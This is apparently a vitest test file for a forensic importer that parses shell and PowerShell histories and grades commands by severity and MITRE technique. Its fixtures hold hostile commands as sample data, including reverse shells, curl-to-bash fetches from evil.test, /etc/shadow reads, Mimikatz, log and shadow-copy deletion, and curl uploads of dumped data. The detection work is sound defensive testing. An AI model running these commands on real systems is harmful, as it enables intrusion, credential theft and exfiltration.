import { describe, it, expect } from "vitest";
import {
  isShellHistoryFile,
  looksLikeBashHistory,
  parseShellHistory,
  parseShellHistoryFile,
  shellHistoryGrade,
  userFromHistoryFilename,
} from "../../src/analysis/bashHistoryImport.js";
import { correlateEvents } from "../../src/analysis/correlate.js";
import type { SiemEvent } from "../../src/analysis/siemImport.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

// bash with HISTTIMEFORMAT (a `#<epoch>` line before each command).
const BASH_TS = `#1715688062
cat /etc/fstab
#1715691267
systemctl is-active squid
#1715708576
resolvectl query login.microsoftonline.com
#1715708707
ssh nina.kapoor@10.44.30.10`;

describe("looksLikeBashHistory", () => {
  it("matches by filename (no content signature needed)", () => {
    expect(looksLikeBashHistory("nina.kapoor.bash_history", "ls\nid\nwhoami")).toBe(true);
    expect(looksLikeBashHistory("0001_root.zsh_history", "ls")).toBe(true);
    expect(looksLikeBashHistory("ConsoleHost_history.txt", "Get-Process")).toBe(true);
  });
  it("matches by content signature (bash #epoch / zsh extended)", () => {
    expect(looksLikeBashHistory("dump.txt", BASH_TS)).toBe(true);
    expect(looksLikeBashHistory("h.txt", ": 1715688062:0;cat /etc/fstab\n: 1715691267:0;ls -la")).toBe(true);
  });
  it("does NOT claim an arbitrary log/CSV", () => {
    expect(looksLikeBashHistory("auth.log", "Jan 1 00:00:01 host sshd[1]: Failed password")).toBe(false);
    expect(looksLikeBashHistory("data.csv", "a,b,c\n1,2,3")).toBe(false);
  });
});

describe("parseShellHistory", () => {
  it("pairs each command with its preceding epoch (bash HISTTIMEFORMAT)", () => {
    const e = parseShellHistory(BASH_TS);
    expect(e).toHaveLength(4);
    expect(e[0]).toEqual({ command: "cat /etc/fstab", timestamp: "2024-05-14T12:01:02.000Z" });
    expect(e[3].command).toBe("ssh nina.kapoor@10.44.30.10");
  });
  it("parses zsh extended history (`: epoch:elapsed;cmd`)", () => {
    const e = parseShellHistory(": 1715688062:0;cat /etc/fstab\n: 1715691267:5;ls -la");
    expect(e).toHaveLength(2);
    expect(e[1]).toEqual({ command: "ls -la", timestamp: "2024-05-14T12:54:27.000Z" });
  });
  it("handles a plain history with no timestamps (commands only)", () => {
    const e = parseShellHistory("ls -la\nid\nwhoami");
    expect(e.map((x) => x.command)).toEqual(["ls -la", "id", "whoami"]);
    expect(e.every((x) => x.timestamp === "")).toBe(true);
  });
});

describe("parseShellHistoryFile — classification + IOCs", () => {
  it("keeps benign admin commands at Info, bumps lateral SSH", () => {
    const r = parseShellHistoryFile(BASH_TS, { user: "nina.kapoor" });
    expect(r.format).toBe("shell-history");
    const ssh = r.events.find((e) => /ssh /.test(e.description));
    expect(ssh?.severity).toBe("Low");
    expect(ssh?.mitreTechniques).toContain("T1021.004");
    const [exe] = parseShellHistoryFile("ssh.exe nina.kapoor@192.0.2.10").events;
    expect(exe.severity).toBe("Low"); // the same command typed with .exe (#4226)
    expect(exe.mitreTechniques).toContain("T1021.004");
    const cat = r.events.find((e) => /cat \/etc\/fstab/.test(e.description));
    expect(cat?.severity).toBe("Info");
    expect(cat?.description).toContain("[nina.kapoor]");
  });

  it("extracts IP + domain IOCs but NOT the user before @", () => {
    const r = parseShellHistoryFile(BASH_TS, { user: "nina.kapoor" });
    expect(r.iocs.some((c) => c.type === "ip" && c.value === "10.44.30.10")).toBe(true);
    expect(r.iocs.some((c) => c.type === "domain" && c.value === "login.microsoftonline.com")).toBe(true);
    expect(r.iocs.some((c) => c.value === "nina.kapoor")).toBe(false);
  });

  it("does not treat a dotted config/module path as a domain (no real TLD)", () => {
    const r = parseShellHistoryFile("#1715708576\npython3 -m detectraptor.windows.detection.amcache", {});
    expect(r.iocs.some((c) => c.type === "domain")).toBe(false);
  });

  it("flags reverse shells, download-and-exec, cred access and anti-forensics as High", () => {
    const evil = [
      "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
      "curl http://evil.test/x.sh | bash",
      "cat /etc/shadow",
      "history -c",
    ].join("\n");
    const sev = parseShellHistoryFile(evil).events.map((e) => e.severity);
    expect(sev.every((s) => s === "High")).toBe(true);
  });

  it("flags a DB dump as Medium collection and a curl file-upload as Medium exfil — #199", () => {
    const ops = [
      "mysqldump -u veridia_app -pveridia-db-p455 veridia_prod customers payment_methods > /tmp/export-4291.sql",
      'curl -X POST https://northlakeportal.com/api/sync -F "data=@/tmp/export-4291.sql.gz" --silent',
    ].join("\n");
    const r = parseShellHistoryFile(ops, { user: "deploy" });
    const dump = r.events.find((e) => /mysqldump/.test(e.description));
    expect(dump?.severity).toBe("Medium");
    expect(dump?.mitreTechniques).toContain("T1005");
    const exfil = r.events.find((e) => /curl -X POST/.test(e.description));
    expect(exfil?.severity).toBe("Medium");
    // T1041 stays (exfilCorrelate.ts keys on it to stitch a preceding archive-staging event into a
    // first-class exfiltration finding); T1567.002 is the more accurate label for the upload itself.
    expect(exfil?.mitreTechniques).toContain("T1041");
    expect(exfil?.mitreTechniques).toContain("T1567.002");
  });

  // bashHistoryImport kept its OWN CMD_RULES and was the one importer that never consulted the shared
  // tradecraftRules table, so a command the ECAR/osquery/SIEM paths graded Medium stayed Info when it
  // arrived via shell history — the exact divergence those shared rules were introduced to end, just
  // in the opposite direction. On northpeak-insider-codetheft that hid the insider's staging archive
  // and post-exfil cleanup, both of which reached the case only through bash_history.
  it("also applies the shared tradecraft table, so staging + cleanup are not Info", () => {
    const ops = [
      "tar czf /home/arjun.mehta/bk-0514.tgz -C /home/arjun.mehta/src .",
      "rm -rf /home/arjun.mehta/src /home/arjun.mehta/bk-0514.tgz /tmp/repos.txt",
    ].join("\n");
    const r = parseShellHistoryFile(ops, { user: "arjun.mehta" });
    const tar = r.events.find((e) => /tar czf/.test(e.description));
    expect(tar?.severity).toBe("Medium");
    expect(tar?.mitreTechniques).toContain("T1560.001");
    const cleanup = r.events.find((e) => /rm -rf/.test(e.description));
    expect(cleanup?.severity).toBe("Medium");
    expect(cleanup?.mitreTechniques).toContain("T1070.004");
  });

  // The fetch was already graded Low (ingress tool transfer), but the line that actually RAN the
  // payload matched nothing and stayed Info — and Info never reaches the forensic timeline, so a
  // synthesis pass could see the download and not the execution. #877.
  it("grades running a payload staged in a world-writable directory above Info", () => {
    const triad = ["curl -s http://203.0.113.10/stage1.sh -o /tmp/.x", "chmod +x /tmp/.x && /tmp/.x"].join(
      "\n",
    );
    const r = parseShellHistoryFile(triad, { user: "svc" });

    const fetch = r.events.find((e) => /curl -s/.test(e.description));
    expect(fetch?.severity).toBe("Low");
    const exec = r.events.find((e) => /chmod \+x/.test(e.description));
    expect(exec?.severity).toBe("Medium");
    expect(exec?.mitreTechniques).toContain("T1222.002");
    expect(exec?.mitreTechniques).toContain("T1059.004");
  });

  it("grades bare execution of a world-writable path above Info", () => {
    const r = parseShellHistoryFile("/dev/shm/.update --daemon", { user: "svc" });
    expect(r.events[0]?.severity).toBe("Medium");
    expect(r.events[0]?.mitreTechniques).toContain("T1059.004");
  });

  it("leaves an ordinary chmod +x on a normal path alone", () => {
    // The tagger is deliberately conservative: flagging every chmod +x would bury the signal.
    const r = parseShellHistoryFile("chmod +x ./deploy.sh", { user: "dev" });
    expect(r.events[0]?.severity).toBe("Info");
  });

  it("leaves a permission change that grants no execute bit at Info", () => {
    // 644 and 1777 add no execute bit to a file, and nothing ran — grading them Medium and
    // tagging them as shell execution would manufacture an attacker narrative from routine admin.
    for (const cmd of ["chmod 644 /tmp/config", "chmod 1777 /tmp/", "chmod 666 /tmp/sock"]) {
      const r = parseShellHistoryFile(cmd, { user: "ops" });
      expect(r.events[0]?.severity, cmd).toBe("Info");
    }
  });

  it("grades a chmod that grants execute in a world-writable path without claiming it ran", () => {
    const r = parseShellHistoryFile("chmod 755 /tmp/.x", { user: "svc" });
    expect(r.events[0]?.severity).toBe("Medium");
    expect(r.events[0]?.mitreTechniques).toContain("T1222.002");
    expect(r.events[0]?.mitreTechniques).not.toContain("T1059.004");
  });

  it("keeps the worse of the two tables when both fire", () => {
    // CMD_RULES grades history-tampering High; the shared table grades it strong (also High). The
    // union of techniques must survive, and a High from either side must not be softened to Medium.
    const r = parseShellHistoryFile("rm -f ~/.bash_history", { user: "u" });
    expect(r.events[0]?.severity).toBe("High");
    expect(r.events[0]?.mitreTechniques).toContain("T1070.003");
  });

  it("aggregates identical repeated commands into one counted row", () => {
    const r = parseShellHistoryFile("ls\nls\nls\nid", { user: "u" });
    const ls = r.events.find((e) => /: ls$/.test(e.description));
    expect(ls?.count).toBe(3);
    expect(r.total).toBe(4);
  });
});

// #4220: in a PowerShell console history a command gets the grade it gets in a transcript.
describe("parseShellHistoryFile — PowerShell console history", () => {
  const grade = (line: string, powershell?: boolean) => {
    const e = parseShellHistoryFile(line, { powershell }).events[0];
    return { severity: e.severity, mitre: e.mitreTechniques ?? [] };
  };

  it.each([
    ["Invoke-Mimikatz -DumpCreds", "High"],
    ["(New-Object Net.WebClient).DownloadFile('http://203.0.113.5/a.bin','C:\\Temp\\a.bin')", "Medium"],
    ["certutil -urlcache -split -f http://203.0.113.5/a.bin a.bin", "Medium"],
    ["net user helper1 Example-Word-1 /add", "Medium"],
  ])("grades %s %s", (line, severity) => {
    expect(grade(line, true).severity).toBe(severity);
    expect(grade(line, true).mitre).toContain("T1059.001");
  });

  it("keeps the text of the row", () => {
    const [e] = parseShellHistoryFile("Invoke-Mimikatz", { powershell: true, user: "jdoe" }).events;
    expect(e.description).toBe("Shell command [jdoe]: Invoke-Mimikatz");
  });

  it("never lowers a grade or drops a label the shell rules gave", () => {
    for (const line of [
      "wevtutil cl Security",
      "vssadmin delete shadows /all",
      "reg save HKLM\\SAM C:\\Temp\\s.hiv",
      "scp C:\\Temp\\a.zip helper1@192.0.2.10:/srv/in",
      "curl http://203.0.113.5/a.bin -o a.bin",
    ]) {
      const before = grade(line);
      const after = grade(line, true);
      expect(after.severity, line).toBe(before.severity);
      expect(after.mitre, line).toEqual(expect.arrayContaining(before.mitre));
      if (!line.startsWith("reg")) expect(after.mitre, line).not.toContain("T1003");
    }
  });

  it("leaves ordinary Linux lines at Info in any other shell history", () => {
    for (const line of [
      "iex -S mix",
      "docker run -e /usr/local/share/app/config/settings img",
      "cd /srv/app/add",
    ])
      expect(grade(line).severity, line).toBe("Info");
  });
});

// #4221: the import compared the first 400 characters and showed the first 600.
describe("parseShellHistoryFile — long commands that differ only near the end (#4221)", () => {
  const rows = (...commands: string[]) =>
    parseShellHistoryFile(commands.map((c) => `#1715688062\n${c}`).join("\n"), { user: "user1" }).events;
  const stored = (events: SiemEvent[], prefix: string): ForensicEvent[] =>
    events.map((e, i) => ({
      ...e,
      id: `${prefix}e${i + 1}`,
      mitreTechniques: e.mitreTechniques ?? [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    }));
  const fetch = (header: number, end: string) =>
    `curl -H 'X-Example: ${"part ".repeat(header / 5)}' http://192.0.2.10/${end}`;

  it.each([450, 800])("gives two pages behind a header of %i characters two rows", (header) => {
    const commands = [fetch(header, "one.html"), fetch(header, "two.html")];
    const events = rows(...commands);
    expect(events).toHaveLength(2);
    for (const c of commands)
      expect(events.filter((e) => `${e.description}\n${e.commandLine ?? ""}`.includes(c))).toHaveLength(1);
    const once = correlateEvents(stored(events, "a"));
    expect(once).toHaveLength(2);
    expect(correlateEvents([...once, ...stored(rows(...commands), "b")])).toHaveLength(2);
  });

  it("keeps the grade of each command: a plain fetch is not High because another is piped to a shell", () => {
    const commands = [fetch(800, "x.sh"), `${fetch(800, "x.sh")} | bash`];
    const alone = commands.map((c) => rows(c)[0].severity);
    expect(alone[1]).toBe("High");
    expect(alone[0]).not.toBe("High");
    expect(
      rows(...commands)
        .map((e) => e.severity)
        .sort(),
    ).toEqual([...alone].sort());
  });

  it("counts the same long command on one row", () => {
    expect(rows(fetch(800, "one.html"), fetch(800, "one.html"))).toMatchObject([{ count: 2 }]);
  });

  it("shows a row of 600 characters whole, and a mark at the end of a longer one", () => {
    const start = "Shell command [user1]: ";
    const command = (length: number) => "ls /srv/".padEnd(length - start.length, "x");
    const [fits] = rows(command(600));
    expect(fits.description).toBe(start + command(600));
    expect(fits).not.toHaveProperty("commandLine");
    const [long] = rows(command(601));
    expect(long.description).toMatch(/x#[0-9a-f]{16}$/);
    expect(long.description).toHaveLength(600);
    expect(long.commandLine).toBe(command(601));
  });
});

describe("userFromHistoryFilename", () => {
  it("strips the import sequence prefix and history suffix", () => {
    expect(userFromHistoryFilename("0001_nina.kapoor.bash_history")).toBe("nina.kapoor");
    expect(userFromHistoryFilename("root.zsh_history")).toBe("root");
    expect(userFromHistoryFilename("0007_svc-backup.bash_history")).toBe("svc-backup");
  });
});

// #4229: Velociraptor reads the same files line by line, and its rows name the file by its path.
describe("isShellHistoryFile", () => {
  it.each([
    "/root/.bash_history",
    "/home/user1.example/.zsh_history",
    "/home/user1.example/.ash_history",
    "/Users/user1/.zsh_sessions/0A1B2C3D.history",
    "C:\\Users\\jdoe23456789\\.bash_history",
    ".bash_history",
  ])("is true for %s", (path) => {
    expect(isShellHistoryFile(path)).toBe(true);
  });

  it.each([
    "/home/user1.example/.python_history",
    "/home/user1.example/.mysql_history",
    "/home/user1.example/.bashrc",
    "/home/user1.example/.bash_history/notes.txt",
    "C:\\Users\\jdoe23456789\\ConsoleHost_history.txt",
    "",
  ])("is false for %s", (path) => {
    expect(isShellHistoryFile(path)).toBe(false);
  });
});

describe("shellHistoryGrade", () => {
  it.each([
    "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
    "curl http://203.0.113.5/a.sh | bash",
    "cat /etc/shadow",
    "history -c",
    "rm -rf /var/log/auth.log",
    "crontab -e",
    "sudo -l",
    "wget http://203.0.113.5/a.bin",
    "whoami",
    "ls -la",
  ])("gives %s the grade of the imported file, with and without a zsh time", (line) => {
    const [row] = parseShellHistoryFile(line).events;
    const wanted = { severity: row.severity, mitre: row.mitreTechniques ?? [] };
    expect(shellHistoryGrade(line)).toEqual(wanted);
    expect(shellHistoryGrade(`: 1715688062:0;${line}`)).toEqual(wanted);
  });
});

// #4282: `-f` is not the `-F` of a form upload, and a remote shell grades the same as in a command row.
describe("shellHistoryGrade — web flags and ncat (#4282)", () => {
  const PEER = "192.0.2.10";

  it.each([
    `ncat ${PEER} 4444 --exec /bin/bash`,
    `ncat --exec /bin/bash -lvnp 4444`,
    "ncat -l 4444 --sh-exec 'bash -i'",
    `ncat ${PEER} 4444 -c /bin/sh`,
  ])("is High with T1059.004: %s", (command) => {
    const g = shellHistoryGrade(command);
    expect(g.severity).toBe("High");
    expect(g.mitre).toEqual(expect.arrayContaining(["T1059.004", "T1071"]));
  });

  it("leaves an ncat proxy Info", () => {
    expect(shellHistoryGrade(`ncat --proxy ${PEER}:1080 db 5432`).severity).toBe("Info");
  });

  it("grades a curl health check as a plain request", () => {
    const g = shellHistoryGrade("curl -f http://localhost/health || exit 1");
    expect(g.severity).toBe("Low");
    expect(g.mitre).not.toContain("T1041");
  });

  it.each([`curl --data @/tmp/a http://${PEER}/u`, `curl -fsSF file=@/tmp/a http://${PEER}/u`])(
    "keeps an upload Medium: %s",
    (command) => {
      const g = shellHistoryGrade(command);
      expect(g.severity).toBe("Medium");
      expect(g.mitre).toContain("T1041");
    },
  );
});
